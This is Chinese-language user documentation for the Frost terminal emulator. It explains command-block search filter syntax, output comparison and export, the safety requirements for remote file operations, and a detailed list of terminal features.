单次复制上限为 1 MiB。若要复制的内容为空、超限、含有控制字符（LF 换行和制表符除外）、
Unicode 替代字符或可能误导显示的不可见字符，剪贴板会保持原样。**Copy match** 只检查匹配片段，
整行超限时仍可复制符合条件的片段。结果正在更新或已失效时不会复制。

若还有更多命中超过 500 条上限、有旧块未能编入索引，或当前筛选范围内有相关的命令或输出被截断，
**Copy results** 会停用。命令范围 **Cmd** 不受输出缺失影响。整批超过 1 MiB 或含不安全文字时，剪贴板保持不变。
仍可用 `Ctrl+Y` 复制单条安全结果。

按 `F1` 或点击 **Filters** 展开或收起语法示例。把筛选条件放在查询开头，用空格分隔。
`@exit:1 @time:>=2s @cwd:/work error` 在退出码为 1、耗时至少 2 秒且记录目录为 `/work` 的块中搜索
`error`。使用 `@time` 时，结果显示精确的毫秒数。每条结果的副行显示 `#编号`，用 `@id:4..9`
可直接浏览编号 4 到 9 的块。

| 字段 | 中文写法 | 匹配规则 |
| --- | --- | --- |
| `@cmd` | `@命令：“cargo test”` | 按命令开头的完整词匹配，多个词用英文或中文双引号括起 |
| `@contains` | `@包含：“test --lib”` | 在命令的任意位置查找连续原文，区分大小写 |
| `@age` | `@距今：<1天` | 从命令结束到打开面板时的间隔，可用 `ms`、`s`、`m`、`h`、`d` 或对应中文单位 |
| `@id` | `@编号：4..9` | 块编号，可从 0 开始 |
| `@exit` | `@退出码：-1` | 整数退出码，可为负数 |
| `@time` | `@耗时：500ms..1.5s` | 每个值都须带 `ms`、`s`、`m` 或 `h`。秒最多支持三位小数 |
| `@cwd` | `@目录："/my dir"` | 精确匹配记录的工作目录。含空格的路径用双引号括起 |
| `@tree` | `@目录树：“/my dir”` | 匹配指定目录及所有子目录。正向筛选与 `@cwd` 二选一 |

要查最近一天失败的测试，输入 `@cmd:"cargo test" @age:<24h @exit:>0 panic`，再把 **Scope** 切到
**Out**，即可只在这些命令的输出里查找 `panic`。`@cmd` 忽略行首空白，区分大小写，保留词间原有空格。
它匹配 `cargo test --lib`，排除 `cargo test-next`、`echo cargo test` 和命令缺失或被截断的块。
不展开别名或路径。正则、大小写和整词开关只控制筛选条件后面的搜索文字。用 `@@cmd:git` 搜索字面量 `@cmd:git`。

例如，输入 `@cmd:cargo @contains:--lib -@contains:--dry-run error` 并选择 **Out**，
可在带 `--lib` 的 Cargo 命令输出中查找 `error`，同时跳过命令中含 `--dry-run` 的块。
`@contains` 直接匹配命令原文，因此 `--lib` 也能匹配 `--library`。
正向条件只能写一次，排除条件可以重复。命令缺失或被截断时，正向条件不匹配，排除条件保留该块。
输入 `@@contains:--lib` 可以搜索字面文本 `@contains:--lib`。

`@age` 的基准时间在打开面板时固定，重新打开时更新。结果显示已过的整秒、分钟、小时或天数，
比较时使用原始毫秒值。`@age:unknown` 匹配结束时间缺失或晚于打开面板的记录。
`@time:>=2s` 仍只看命令执行耗时，可以与 `@age` 组合。

例如，`@tree:/work` 匹配 `/work` 和 `/work/app`，排除 `/worker`。
目录树按记录的绝对路径逐段比较，不访问文件系统，也不解析符号链接。
路径可带末尾的 `/`，不能含重复斜杠、`.` 或 `..` 路径段。
含空格时可用英文或中文双引号括起整个路径。

数值支持精确匹配、`>`、`>=`、`<`、`<=` 和包含两端的 `..` 范围。退出码、耗时和目录可用
`unknown` 筛选未上报的值。Shell 未上报启动目录时，记录的可能是命令结束时的目录。
每个正向条件只能用一次。要排除匹配的块，在字段前加 `-`，同一字段可排除多次。

- `@tree:/work -@tree:/work/vendor -@cmd:git -@cmd:"cargo fmt" error` 在项目中搜索 `error`，跳过依赖目录和两类命令。
- `-@exit:0` 仍会保留退出码未知的块。再加 `-@exit:unknown` 可只看明确失败的块。命令缺失或被截断时，`-@cmd:git` 也会保留该块。
- `@@exit:1` 搜索字面文本 `@exit:1`，`@-@cmd:git` 搜索字面文本 `-@cmd:git`。无效条件会暂停选择和复制。

- **All / Failed / Success / Slow / Bookmarked / Unread / Background** 与查询中的筛选条件同时生效。
  各按钮按类别统计满足查询中元数据条件的所有保留块。文字搜索和 **Scope** 不影响计数。
  缺少保留文本或超出索引预算的块可能计入数量，但不会出现在结果列表中。
  `Tab` / `Shift+Tab` 遍历筛选。Success 只接受明确的成功退出状态，未知状态不计入成功。
- **Unread** 与标题栏共享阅读进度。查看历史时新完成的块保留为未读，点击 **Reading** 状态胶囊回到底部并
  标记已看到的完成块。在 Block 模式下，编辑命令时可以继续查阅历史。按 Enter 或点击发送按钮提交命令后，
  视图会自动回到底部并跟随新输出。
- **All / Cmd / Out** 限制搜索与浏览的文本范围；大小写、正则、全词和书签操作继续可用。
  **Slow** 旁显示当前耗时门槛，**Refresh** / `F5` 刷新完成块索引。
- 日志中有大量重复行时，点击 **1 per block** 或按 `Ctrl+G`，每个命令块只显示第一处命中。搜索会跳过该块的其余行，避免重复日志占满 500 条结果。
  **All** 优先显示命中的命令，命令未命中时显示第一条匹配的输出行。只想看输出可选 **Out**。再按 `Ctrl+G` 恢复逐行结果。
  按 `Ctrl+W` 开启整词匹配时，命令块搜索和终端查找使用相同的 Unicode 单词边界。
- **Completed output → Collapse all / Expand all** 批量收起、展开本 pane 的已完成输出。
  折叠沿用真实输出来源校验，不写入 PTY，也不影响正在运行的命令、提示符草稿、原始复制或输出快照。
- 窄窗口、矮窗口和较大字体采用固定查询框加单一滚动区；正常窗口为结果预留独立滚动空间，
  控件和帮助不会挤占或覆盖结果。

索引构建与匹配均在后台进行，快速编辑只保留最后一份待搜索条件。旧结果更新期间会变淡且不可
操作，关闭、重开或切换 pane 后的旧任务不能回写新浏览器。源文本仍限制为 8 MiB、索引为
16 MiB、结果为 500 项；达到上限时明确提示较旧内容未被索引或搜索。

## 比较两次命令输出与导出所选记录

在 Block 或 Unified 模式按 `Ctrl+Shift+P`，搜索“对比上次输出”，选择
**Compare Output with Previous Run**。选中一个块时从该块向前查找，未选中时从最近完成的
命令开始。也可选中一个命令块，按 `Ctrl+Shift+I` 打开 **Review selection**，点击
**Compare previous**。

Frost 在同一窗格的保留记录中查找最近一次匹配。原始命令文本和记录的工作目录必须分别
完全相同。命令被截断、Shell 未上报原文或缺少有效的绝对路径时，无法自动配对。
如果 Shell 未上报启动目录，记录的可能是命令结束时的目录。路径相同也不能证明两次运行
在同一台远端主机上。如果最近一次匹配的输出已被回收，比较会停止，不会跳过它去比较
更早的结果。比较在后台读取快照，不重跑命令，也不改变原选区。自动配对的报告不提供选区导出。

要手动比较，选中两个已完成的命令块，在 **Review selection** 中点击 **Compare output**，
或在命令面板选择 **Compare Selected Block Output**。按住 `Shift` 点击可扩展连续选择，
按住 `Ctrl+Shift` 点击可逐个选择不相邻的块。窄窗口的 **Review selection** 在 **Actions** 菜单内。

报告按终端顺序展示 Before / After，附带块 ID、原命令、工作目录、退出结果、耗时与完成来源。
红色 `-` 表示较早输出中的删除行，绿色 `+` 表示较晚输出中的新增行。相邻的增删行算作一处变化。
按 `F7` 跳到下一处，`Shift+F7` 跳到上一处，到达边界后循环。首次向前跳到第一处，反向跳到
最后一处。高亮区显示当前变化，工具栏显示序号和各侧的起始行号，行号从 1 开始。

想逐处查看新出现的输出时，点击 **Added**。**Removed** 只看删除，**Replaced** 只看同时有增删的组，
**All** 恢复全部。按 `Ctrl+F7` 向前切换类型，`Ctrl+Shift+F7` 反向切换，跳过计数为零的类型。
当前变化仍符合条件时保留选择，否则选中第一处。此时 `F7` 和 `Shift+F7` 只在所选类型内循环。
计数以报告显示的组为准。切换类型不隐藏正文，也不改变 **Copy comparison** 复制的完整报告。

较长的相同片段默认折叠，标出省略行数，每处变化前后保留三行上下文。按 `Ctrl+G` 切换
**Show all lines** 和 **Focus changes** 时保留当前变化。选定变化后，按 `Ctrl+C` 或点击
**Copy change** 只复制本处增删行及相关的行尾提示。报告有限制时，会在片段开头附上比较摘要。
**Copy comparison** 始终复制未折叠的完整报告，包含来源和限制说明。若显示内容被裁剪，
只能跳转到报告中实际显示的变化。关闭或重开 Review 后，旧计算不能覆盖新报告。

需要把改动前后的内容粘到编辑器时，先按 `F7` 选中一处变化，再用 **Copy before**（`Alt+1`）
复制旧行，或用 **Copy after**（`Alt+2`）复制新行。窄窗口中按钮显示 **Before** 和 **After**。
复制内容取自输出快照，保留原有的制表符、正负号、LF 或 CRLF，末行没有换行符时也不会补上。
纯新增没有旧行，纯删除没有新行。内容不安全的一侧会禁用，报告被裁剪、采集不完整或只能粗略对齐时，两侧都禁用。

审阅选区时，**Export selection MD / JSON** 和同名命令面板动作只导出当前选中的记录，
支持不连续选择。文件保存为 `selection-*.md/json`，完成提示显示实际路径。默认最多
128 个块，源文本仍遵守 16 MiB 上限。任一块缺失或失效都会取消整次导出，不会退回整会话
或只导出剩余部分。选择改变后需重新打开 Review。

Markdown 会话和选择导出会汇总成功、失败、退出状态未知和后台输出的块数。报告开头最多列出 8 个失败块的文内链接与退出码，另有失败时显示剩余数量。若命令或输出被截断，或输出已不可用，**Capture limits** 会列出相应数量。JSON 保持原有 v1 格式。

比较和所选导出都使用完成时保留的输出快照。输出已被回收时明确显示 unavailable，
不会用当前屏幕行代替。已有截断、每侧 256 KiB / 4096 行比较上限、较大差异的粗略对齐
以及显示裁剪都会提示。相同的部分输出不能证明完整运行结果相同。原有全会话导出入口
继续可用。

可配置动作包括 `block:compare_previous`、`block:compare_selected`、`block:export_selected_markdown`、
`block:export_selected_json`，默认不占用额外快捷键。

## 远端文件操作的安全依赖

SSH/Docker 的浏览、新建和单文件上传不需要 Python。远端重命名、复制
（文件和目录）以及目录上传需要 Linux、Python 3、libc 的 `renameat2`，
以及目标文件系统支持 `RENAME_NOREPLACE`。探针会先在目标目录创建私有小型测试目录
验证能力；缺失、跨文件系统或不支持时明确失败，不降级为可能覆盖既有数据的
“先检查、再重命名”，也不会自动安装软件。单文件上传采用私有暂存和原子硬链接发布。
本地重命名/下载发布同样要求原子 no-replace 支持。

子进程组清理只覆盖仍在该组内的后代。即使后代另建会话并保留管道，
文件操作自身的非阻塞读写与取消/超时仍会结束；这不是对逃逸进程的系统级隔离保证。

## 主要能力

- 多标签、拖动排序、快速标签切换，以及 tmux 风格的树状分屏（任意 pane 可再沿任一方向嵌套拆分）
- 按 `Ctrl+Shift+L` 打开快速切换器，**Active** 标出当前标签。用 ↑/↓ 或 `Ctrl+P` / `Ctrl+N` 选择后，即使后台标题更新或标签重排，选择也会跟随原标签。没有匹配或所选标签已离开列表时，按 Enter 会保留筛选框，可继续输入或重新选择。
  - 输入 `#12` 可定位标签栏中从左数第 12 个标签。输入 `is:split -is:active build` 可在其他分屏标签中按标题搜索 `build`。
  - 用 `panes:2`、`panes:2+`、`panes:2-4` 按窗格数筛选，分别表示两个、至少两个、两个到四个。放大某个窗格后仍按完整布局计数。`窗格数：2+ -状态：当前` 查找其他分屏标签，`-panes:2 is:split` 排除双窗格布局。条件放在标题前，也能与 `pane:` 组合。新增别名 `is:current` 和 `状态：私密`。Page Up / Page Down 会根据当前视口和标题换行高度翻页。
  - 输入 `#3.2` 可直接切到第 3 个标签的第 2 个窗格，编号与分屏标题栏一致。切换时保留窗格的放大状态。
  - 输入 `窗格：` 或 `pane:` 列出所有窗格。加上标题可查找未聚焦的窗格，例如 `#3 pane:build` 在第 3 个标签内查找，`状态：当前 窗格：日志` 只查当前标签。分屏按窗格标题匹配，单窗格标签沿用标签名。隐藏标题时两者都只匹配 `Private`。
  - 用 `mode:shell`、`mode:block`、`mode:unified` 或 `mode:chat` 筛选标签的显示模式。同一标签下的窗格共用该模式。`模式：统一 窗格：日志` 查找统一模式下的日志窗格，`-mode:chat is:split` 排除聊天模式。`pane: mode:block` 列出命令块模式的窗格，`pane:mode:block` 则按标题查找字面量 `mode:block`。
  - 状态条件放在标题前，可组合 `is:pinned`（置顶）、`is:marked`（标记）、`is:split`（分屏）、`is:zoomed`（放大）、`is:active`（当前）和 `is:private`（隐藏标题）。中文写法如 `状态：分屏 -状态：当前`。
  - 用 `title:#12` 或 `标题：is:pinned` 搜索含有这些文字的标题。无效编号或互相矛盾的条件会显示提示。
- 启用 `restore_session` 后，重启时最多恢复 32 个可保存的终端。超过上限时会提示一次，优先保留当前标签的窗格，其余按会话原顺序补足。保留下来的标签维持原来的相对顺序和分屏关系。这个上限不影响正在运行的终端。
- 启用 **Hide Title Details** 后，重命名输入框会遮盖标题。取消保留原名，清空后提交可恢复跟随 Shell 标题。标签退出或并入分屏时，对应的菜单和改名草稿会一起关闭。
- 拖动普通单-pane tab 到目标 pane 的四边即可无损并入分屏；拖动分屏标题栏回 tab 栏即可恢复为普通 tab。拖动悬停标签约半秒会预览目标页，中心释放安全取消，现有 PTY 不会重启或复制
- 可搜索当前屏幕与近期回滚。点击 **W** 或在查找框内按 `Ctrl+W` 切换整词匹配，可与大小写及正则模式组合。查找 `C++`、`--help` 或中文词时，两侧都不能紧邻 Unicode 单词字符。自定义窗格或标签导航快捷键优先。按 ↑ 或 ↓ 召回历史查询及其匹配模式，返回时保留输入草稿。
- 输入查询时保持当前滚动位置。若首项已在屏幕上高亮，第一次按 `F3` 会前进到下一项。若首项位于屏幕外或折叠块中，第一次按 `F3` 仍从首项开始。按 `Shift+F3` 可反向查找。
- 同一行有多处命中时，查找栏会显示命中行数。例如 `1/5 · 3 rows` 表示 5 处命中分布在 3 个物理行。按 `Ctrl+↓` 或 `Ctrl+↑` 跳到下一行或上一行的首个匹配，首尾循环。若只有一个命中行，当前匹配保持不变。
- 当前命中靠近终端顶部时，查找栏会移到底部。跳到末尾附近时，查找栏会回到顶部。在中间几行连续查找，按钮会留在原位。分屏时只看当前窗格里的高亮位置。
- 按 `Ctrl+Home` / `Ctrl+End` 或点击 **First** / **Last**，直达当前搜索范围内的首个或末个匹配。导航不会扩大扫描范围。
- 有两处以上匹配时，在终端查找框按 `Alt+G` 或点击 **Go to…**。输入从 1 开始的匹配编号，按 `Enter` 或点击 **Go** 定位，按 `Esc` 取消并返回原查询。支持半角和全角数字。同一行的多处匹配分别计数，例如一行有两处匹配时，输入 `２` 可直达第二处。
- 编号只涵盖已收集的结果。输出变化后，确认时会按最新结果重新检查编号。超出范围时可直接修改，切换窗格或主屏与备用屏幕后须重新选择。
- 在 Vim 等全屏应用使用备用屏幕时，查找范围仅包含当前网格。退出备用屏幕后，可再次搜索主屏历史。
- 默认字素模式下，`Ctrl+Shift+F` 能在屏幕和回滚中查找带组合音标的文字和带肤色的表情。匹配到其中一部分也会高亮整个字素，正则 `.` 在同一列范围内只停一次。查找保留原始字符序列，预组合的 `é` 和 `e` 加组合重音仍是两种写法。
- 查找从最新输出向前扫描，最多读取 8,192 行，最多显示 20,000 个匹配。8 MiB 扫描预算对普通纯文本历史按存储的 UTF-8 字节数计费，其他行按每格 4 字节估算，另计原始字素标注的字节数。出现 **Partial** 时，较早的输出未全部搜索。
- 输出变化时，查找栏会显示 **Updating…** 并暂时隐藏过期高亮。前后跳转会立即刷新结果。若当前匹配在折叠块内，按 `Ctrl+Enter` 或点击 **Reveal match** 可展开该块并定位，达到匹配数量上限后仍可使用。
- 在终端查找栏按 `Ctrl+Y`（**Copy match**，窄窗口为 **Copy hit**）复制当前匹配的原文。比如忽略大小写查找 `warning`，命中 `Warning` 时复制的是 `Warning`。按 `Ctrl+Shift+Y`（**Copy row**）复制命中所在的物理行，不加换行，也不拼接自动折行的相邻行。两种操作都保留终端选区和提示符草稿。自定义标签或窗格导航快捷键优先。
- 在终端查找框内按 `Ctrl+Alt+Y` 复制全部命中行。命中多行时也可以点击 **Copy N rows**（窄窗口为 **All rows**）。每个物理行只取一次，内容相同但行号不同的行都会保留。按终端顺序用 LF 分隔，末尾不加换行，范围包括回滚和折叠块里的匹配。
- 按 `Ctrl+Alt+Shift+Y` 只复制每处匹配的原文。多处命中时也可点击 **Copy N hits**（窄窗口为 **All hits**）。按终端顺序逐项输出，用 LF 分隔，末尾不加换行。同一行里的多处命中、重复项和重叠的字面匹配都会保留。例如在 `Warning: WARNING` 中忽略大小写查找 `warning`，会分别得到 `Warning` 和 `WARNING`。
- 查找结果显示 **Partial**、达到 20,000 处上限，或待复制的内容含不安全字符、超过 1 MiB 时，批量复制会停止，剪贴板保持原样。仍可用 `Ctrl+Y` 复制安全的当前匹配，或用 `Ctrl+Shift+Y` 复制安全的当前行。
- 重新打开查找栏会选中上次的查询，直接粘贴即可替换。查询按 UTF-8 计算，最多 4 KiB。超长、含控制符或不安全显示字符的查询会被拒绝。查询出错、粘贴待处理或结果更新时，无法复制旧结果。复制内容含不安全字符时，剪贴板保持原样。
- 选中文本后按 `Ctrl+Alt+R` 打开查找替换面板。可按字面或正则匹配，切换大小写、全词和全部替换。全词模式也支持 `--help`、`C++` 这类带标点的词。留空替换字段可删除匹配内容。结果最多 256 KiB，可复制到剪贴板或回填到提示符，回填不会执行命令，原始回滚内容保持不变。
- UTF-8、中文宽字符、True Color、256 色、鼠标报告、括号粘贴和扩展键盘协议
- 支持单线、双线、波浪线、点线和虚线下划线（SGR `4:1` 到 `4:5`），宽字符和相邻的不同颜色片段保持对齐
- Kitty 图像直接传输（`f=100` PNG、`f=24` RGB、`f=32` RGBA），协议的结构层与 anvil/2/4 共用 `jterm_core::kitty_graphics`；带传输、像素、解压内存和放置数量上限，并对带 `i=`/`I=` 的命令回送 `OK` / `EINVAL` / `ENOTSUP` / `ENOENT` 应答
- 文件侧栏、路径插入、链接识别、命令面板、主题编辑和实时设置
- 在普通文件的文本预览中按 `Ctrl+G` 选中行号框，输入 `42`、`L42` 或 `#L42` 后按 Enter 跳到第 42 行。`$` 跳到最后一行。
  已选中一行时，用 `.+10` 向后跳 10 行，`.-10` 向前跳 10 行。`+10` 仍表示第 10 行。超出范围会保留原选择。
  输入 `12:5`、`L12:5` 或 `#L12:5` 可定位到第 12 行第 5 个 Unicode 字符。列号从 1 开始，中文字符占一列。空行不接受列号。
  点击 **Copy location** 复制已选中的源文件位置。例如 `/work/src/lib.rs:12:5` 表示第 12 行第 5 个字符，跨行选择会复制为 `/work/src/lib.rs#L8-L12`。未指定列时只带行号，定位到查找结果时可带命中起始列。
  在行号框或预览查找框内按 `Ctrl+Alt+Y` 也可复制位置，已自定义该快捷键时请用按钮。未提交的行号草稿不会改变复制目标。
  打开 **Find** 后，`F3` 和 `Shift+F3` 从定位的字符开始向后或向前查找。如果该字符在命中词内，先选中这个词。
  在预览的查找框内按 `Ctrl+↓` 或 `Ctrl+↑`，跳到下一个或上一个命中行的第一处匹配，越过末尾或开头时循环。尚未选中结果时，分别从首个或末个命中行开始。
  `Ctrl+Home` / `Ctrl+End` 直达第一处或最后一处匹配。同一行多次命中时，`2/5 · 3 lines` 表示当前是第 2 处，5 处匹配分布在 3 行。将鼠标移到计数上可查看可用快捷键。
  在预览查找框按 `Alt+G`，输入匹配编号并按 `Enter`。也可以按 `Ctrl+G`，在行号框输入 `@4` 跳到第 4 处匹配。只输入 `4` 仍然跳到第 4 行。
  编号从 1 开始，按文件顺序计算当前范围内已找到的每一处匹配，同一行也可有多个编号。跳转后按 `F3` 继续查找。编号越界时保留原选择，按 `Esc` 可取消编号输入。
  勾选 **Regex**，或在查找框内按 `Alt+R`（未自定义该快捷键时），可按行使用 Rust 正则。比如 `^warn(ing)?\b` 匹配行首的 warn 或 warning。可同时使用 **Case** 和 **Whole word**。`Ctrl+R` 仍用于刷新文件。
  用行号框选中一行或一段（如 `8-12`），再打开 **Find** 并勾选 **In selection**。查找框内也可按未被自定义的 `Alt+S`。
  搜索、前后跳转和复制命中行将限定在原行号范围。修改查询或另行跳转不会改变范围，位置仍使用文件原始行号。
  重载后若文件变短导致范围越界，搜索会暂停。取消勾选或关闭 **Find** 即可恢复全文查找。
  查询最多 256 个字符。无效表达式会显示错误，零长度匹配会跳过。最多索引 4,096 处匹配。正则编译上限为 2 MiB，按每次搜索剩余行长累计的扫描预算为 16 MiB。若显示 **Partial scan**，仍可在已找到的结果间跳转。
  在查找框内按 `Ctrl+Y` 复制当前匹配的原文。还没选中匹配时，先用 `F3` 定位。按 `Ctrl+Alt+Shift+Y` 或点击 **Copy hits** 可复制全部匹配原文，每处一项，用 LF 分隔，保留重复项，末尾不加换行。
  两种复制都保留原文大小写，并遵守 **In selection** 范围。结果不完整时仅可复制已定位的安全单项。这两个复制快捷键仅在未自定义时生效。
  点击 **Copy N lines**，或在查找框有焦点且快捷键未自定义时按 `Ctrl+Shift+Y`，按文件顺序复制所有命中行。同一行只取一次，保留缩进、制表符和行间原有的 LF 或 CRLF，省去最后一行的行尾符。
  结果不完整或文件重载失败时，批量复制不可用。命中行含不安全字符时无法复制整行，但如果匹配片段都安全，仍可用 **Copy hits** 复制这些片段。
  输入 `8-12`、`#L8-L12` 或 `#L8-12` 可选中第 8 至 12 行。**Copy lines** 保留中间的原始换行符，省去最后一行的行尾符。
  也可以单击一行，再按住 Shift 单击另一行。继续按住 Shift 单击可从原来的起点向上或向下调整范围，复制时按文件顺序排列。
  相对跳转以首行为准。刷新时保留所选范围，若文件变短导致范围越界，复制按钮会禁用。
- OSC 8 显式超链接会随网格、scrollback 与 resize/reflow 保留；`Ctrl+单击` 打开时与文本
  检测链接共用同一套安全策略，只允许无凭据、无视觉欺骗的绝对 HTTP(S) URL。URI、id 和
  会话内链接表均有硬上限，过期 viewport 点击会按投影版本拒绝而不会误开新位置的目标。
  文本链接可以跨越自动折行，前面的宽字符按实际占用的列计数。显式链接覆盖其中一段时，其余片段不会单独打开。
  纯日志行会跳过不必要的链接扫描，OSC 8 的纯文字标签仍可点击。
- 文件侧栏按目录异步懒加载，支持返回上级与刷新；慢盘、NFS/FUSE 不再阻塞主界面。侧栏还可通过
  `[[remote_hosts]]` 原生浏览 SSH 主机与运行中的 Docker 容器（无需 sshfs）：远程一侧只运行一段
  标准 POSIX sh 探测脚本（经 `ssh` / `docker exec` 的 stdin 传入）。右键任意节点或空白区可打开
  文件操作菜单：新建文件/目录、重命名、删除（含确认框）、复制/剪切/粘贴、复制路径与刷新，
  本地与远程行为一致；`Ctrl+点击` 多选、`Shift+点击` 按可见顺序框选范围，多选后删除/复制/剪切/
  复制路径按批处理（逐项失败不中断、末尾汇总；删除确认框列出数量与前几个路径）。标题栏的
  ⌕ 按钮打开行内名称过滤：大小写无关子串匹配已加载的树（命中项与其祖先保留并强制展开，清空后
  恢复原展开状态，不产生新的目录扫描）。标题区的 **Hidden** 开关统一控制本地与远端点文件；每次
  切换都以新 generation 刷新当前根，旧可见性策略下的慢响应无法回写新树。刷新尤其针对慢远端采用
  stale-while-refresh：现有行、已加载子树与展开状态继续可见；成功结果按路径与类型增量对账，失败则
  保留最后一次成功内容并内联显示错误；初次加载错误和任意目录的刷新错误都提供可聚焦的 **Retry**，
  并明确区分 Loading 与 Refreshing。导航条、面包屑、过滤框与状态行固定在树上方，不随文件列表滚动。
  树按视口虚拟化绘制（大目录只构建可见行）。点击 Files 面板、打开 Files 或 `Ctrl+\` 切到 Files 会
  获得键盘焦点（dock 出现 accent 描边）：方向键走树，Left 折叠或跳到父行，Right 展开，Enter 与
  单击同义，Space 多选，Delete 打开既有删除确认，Shift+F10 / 菜单键打开右键菜单（菜单内可用
  方向键和 Enter），Ctrl+F 打开已加载树的名称过滤。Esc（无菜单/过滤时）或点击终端会把键盘交还 PTY。
  Files 在指针位于其范围内 **或** 拥有键盘焦点时支持裸 `F5` 与 `Alt+Left/Right/Up/Home`；无焦点且
  指针在终端时，这些键仍进 PTY。每个目录请求另有同 generation 的 request id 与取消令牌；同路径新请求、根代次或
  位置变化会主动退役排队与在途 list，排队任务在启动 SSH/Docker 前失败关闭，在途任务复用进程组
  watchdog 终止并回收。目录扫描由有界 coordinator 调度：最多 2 个并发、64 个排队，且每个远端
  authority 最多排队 16 个；根刷新与 Retry 优先，同时每 3 个高优先任务后给懒加载一次机会，高优先
  请求只能替换同 authority 的懒加载，同路径排队请求合并，溢出拒绝和 worker 异常都会回写明确终态；
  每个 authority 最多占一个执行槽，不可达主机不会同时堵住 Local 与另一远端。
  coordinator 还显示最老排队时间和最近一次排队/执行耗时。错误按超时、连接、权限、无效响应等类型
  归类并只显示脱敏、单行、Unicode 安全文案；transport 失败按 authority、权限/不存在按 path 做
  2–60 秒分类指数冷却，显式 Retry 只旁路一次；无排队/在途引用的过期冷却会在后续调度时清理。
  每个成功快照记录更新时间，超过 5 分钟会标为 stale；
  Files 可见时每轮至多低优先重验两个最老的可见/展开陈旧目录，刷新失败继续显示 last-good 的年龄。
  文件操作完成后只重扫真正受影响的父目录（含折叠目录缓存），不再用根刷新掩盖嵌套目录陈旧；成功
  rename/move 会按组件前缀恢复选择与 anchor，失败或取消也会重扫可能已在远端生效的父目录。对账按
  本次目录子树清理已消失路径的选择、悬停、拖放和延迟操作，跨父目录移动不会被先返回的扫描误删。
  Remote 路径导航先扫描候选目录，成功才原子换根；失败或乱序响应保留原树、选择和展开状态。
  标题栏提供 Back/Forward/Parent/Home、≤32 项成功历史、可点击面包屑与安全绝对路径栏；路径栏拒绝
  超长、相对、`.`/`..`、控制与 Bidi 输入。指针在 Files 上或 Files 拥有键盘焦点时可用 `Alt+Left` /
  `Alt+Right` / `Alt+Up` / `Alt+Home`，目录右键的 **Open Folder** 可把该目录设为当前根。成功离开的根进入按
  authority + path + Hidden 策略隔离的 8 项缓存，返回时仅在候选扫描成功后复用幸存子树；文件操作
  精确失效受影响父目录的缓存。Remote Home 复用切换位置时已验证的绝对 UTF-8 home，不重复启动探针。
  Remote list v4 由客户端下发 `4096 + 1` 硬上限与隐藏策略，远端到限即停，第 4097 项可靠标记
  “仅显示前 4096 项”。非法 UTF-8/非单组件/重复路径不会生成可操作行，目录符号链接按文件显示且
  不可展开。跨位置粘贴即为上传/下载（不同远端文件系统经本地临时中转；
  同一主机的保存 profile 与临时 live socket 直接复制/移动），
  文件按流式传输、目录经 tar 转发（目录上传在解包前原子拒绝同名目标），实时显示传输进度
  （可随时取消，取消不会留下半截文件），全程有 512 MiB 上限与超时保护，远端失败会在面板内联显示。
  从系统文件管理器把文件/目录拖放到文件树即可导入：落在目录行上导入该目录（该行会高亮为放置目标）、其余位置导入当前根目录，
  远程位置走同一条上传通道；一次拖放最多 256 项、总量不超过传输上限，同名目标逐项拒绝。
  Files 标题区的 **Terminal here** 会从当前本地树根新建标签；远端时入口明确显示
  **Remote terminal (default dir)**，复用同一 profile 连接并进入其默认目录。远端 profile 列表
  之外，直接在本地 pane 输入 `ssh user@host -p 22`（包括 jsh 实际生成的受信 launcher）也会自动识别
  真实前台进程：优先切到唯一匹配的已保存 profile，否则建立该会话专属的临时远端树；连接探测
  成功前保留原树，SSH 退出后远端树仍可继续使用。受信 jsh 连接会复用其 ControlMaster socket；
  二次探测失败后 Files 内可直接 Retry。终端输出或 OSC 文本不能
  触发连接，带远程命令或会重复执行本地 helper 的 SSH 参数会安全跳过；密码连接无法供无交互文件
  探针复用时会提示配置 key、agent 或 control socket，而不是清空当前树。远端 profile 列表编辑或
  热重载后，活动位置只在旧 profile 的完整身份于新列表中恰有一个匹配时重映射；删除、修改或
  重复身份都会安全回到 Local，并作废旧选择、文件剪贴板、对话框、拖放计划与传输。远端 home 探测
  在手动切换 profile 时失败会回到可用的 Local 树并保留内联错误，可直接重新选择 profile 重试。
- 自动保存标签工作目录并恢复会话；多实例之间不会互相覆盖恢复数据
- OSC 10/11/12 动态颜色、OSC 52/5522 剪贴板和桌面通知
- OSC 133 Block mode：完成命令、Background 输出和当前输入/运行区以主题相对卡片呈现（状态条、轻染色、圆角、状态/耗时徽标，支持普通与 Compact Block Spacing），空闲提示符处、用户编辑前的异步输出会形成 Background 块，运行中块实时显示已用时间——
该徽标锚定在运行卡片**当前可见的顶部行**，命令输出滚过一屏后仍然可见并继续走秒；
完成块的徽标在行尾空白不足时会逐级缩短（依次舍去完成时刻、生命周期文字、耗时、信号名），
而不是整条消失，任何缩短形式都保留结果字形，非健康生命周期保留 `~` 标记；支持块选择、右键动作、书签、失败/慢命令/Background 筛选、复制/回填、多块 Markdown、整会话 Markdown/JSON 导出与跨块搜索，历史修剪后已捕获的块输出仍可搜索和复制
- 持久化命令历史与模糊选择器（`Ctrl+Shift+H`）：完成的命令连同目录、退出码写入与 anvil/forge 同格式的 JSONL 索引（从不保存输出），跨重启召回；历史在后台加载，加载期间可输入查询、切换筛选或关闭面板，旧加载不会覆盖重新打开的面板；可组合当前目录、成功/失败筛选与重复命令折叠，显示匹配总数；Enter 只把选中命令回填到打开选择器的 pane，不自动执行；加载期间切换焦点不会改投其他 pane，原 session 已退出时明确拒绝回填
- 参数化 workflow（`Ctrl+Shift+M`，或命令面板的 **Workflows** 动作）：从 `~/.config/frost/workflows/`、`FROST_WORKFLOW_DIR`、XDG 数据目录与内置示例（`scripts/workflows/`）加载与 anvil/ember/forge **同一份** TOML/YAML 模板库（自 2026-08-29 起四个终端共用 `jterm_core::workflows` 这一份加载/校验/渲染实现，因此同一个文件在哪个终端里打开都是同一个意思），同名时靠前的目录优先；带参数的模板先弹出逐参数表单（声明了 `default` 的参数预填该默认值，每行的 **Reset** 可恢复该默认值），渲染结果只回填到提示符供人工审阅，绝不自动执行；**文件里没有声明 `default` 的参数不再被当作空串**——留空（或只填空白）时 Insert 会拒绝并提示 `missing values: <参数名>`，这些行在按下 Insert 之前就带 `(required)` 标记，详见下方“workflow 参数的必填约定”；命令经共享 review-only 边界校验，拒绝控制字符与视觉欺骗字符，文件大小/数量均有上限，符号链接与特殊文件直接拒绝
- 持久化 AI Chats（`Ctrl+Shift+Alt+A`，或命令面板的 **AI Chats** 动作）跨重启保存会话；命令面板的 **Ask AI: Generate Command** 可把自然语言请求生成可编辑的命令草稿，经过提示符与输入安全门后只回填供人工审阅，绝不自动执行
